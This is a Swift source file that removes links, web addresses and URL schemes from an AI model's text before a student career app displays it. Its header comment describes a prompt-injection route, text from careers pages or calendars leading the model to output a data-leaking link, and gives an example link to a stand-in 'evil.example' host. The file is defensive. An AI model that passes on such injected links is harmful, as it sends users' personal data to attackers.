import Foundation

// What the app does to the model's text before showing it. Plain Foundation, so the eval script
// compiles this exact file too (evals/Sources/CareerPilotEvals/AIDisplay.swift is a link to it).
//
// Safety: the model reads text the student didn't write (job titles and companies from careers
// pages, event descriptions from Stanford's calendar). If that text carries a prompt injection,
// the way it could get the student's data out is a link: "[Verify profile](evil.example/?n=Olivia)"
// that the student taps. The first baseline eval showed the on-device model copies such links
// into its answers every time (evals/results/1-baseline). So no AI text the app shows can contain
// a working link: links become their label, bare web addresses become "[link removed]", and the
// chat's Markdown is rendered with every link attribute removed. The model has no other way to
// reach the outside world (no tools, no network), so this closes the "external communication" leg.

enum AIDisplay {
    static let removed = "[link removed]"

    /// Markdown links and images: [label](target) and ![alt](target).
    private static let markdownLink = #"!?\[([^\]]*)\]\([^)]*\)"#
    /// <https://...> autolinks, http(s)://..., www....
    private static let webAddress = #"<?\b(?:https?://|www\.)[^\s>)]+>?"#
    /// Bare domains like careerverify.example/v?n=Olivia (no scheme), which some apps auto-link.
    private static let bareDomain = #"\b[a-z0-9-]+(?:\.[a-z0-9-]+)*\.(?:com|org|net|io|co|edu|gov|us|uk|example|ly|ai|app|dev|me|info|xyz|link|site|online)\b(?:/[^\s)]*[^\s).,!?;:'"])?"#
    /// mailto:, tel:, sms: and other schemes that open another app.
    private static let otherScheme = #"\b(?:mailto|tel|sms|javascript|data):[^\s)]+"#

    /// Text with every link turned into plain text.
    static func clean(_ text: String) -> String {
        var t = text.replacingOccurrences(of: markdownLink, with: "$1", options: .regularExpression)
        for pattern in [webAddress, otherScheme, bareDomain] {
            t = t.replacingOccurrences(of: pattern, with: removed, options: [.regularExpression, .caseInsensitive])
        }
        return t
    }

    /// The chat bubble's text: keeps the **bold** and *italics* the model writes, never a link.
    static func attributed(_ text: String) -> AttributedString {
        let cleaned = clean(text)
        var result = (try? AttributedString(
            markdown: cleaned,
            options: .init(interpretedSyntax: .inlineOnlyPreservingWhitespace))) ?? AttributedString(cleaned)
        for run in result.runs where run.link != nil {
            result[run.range].link = nil
        }
        return result
    }
}
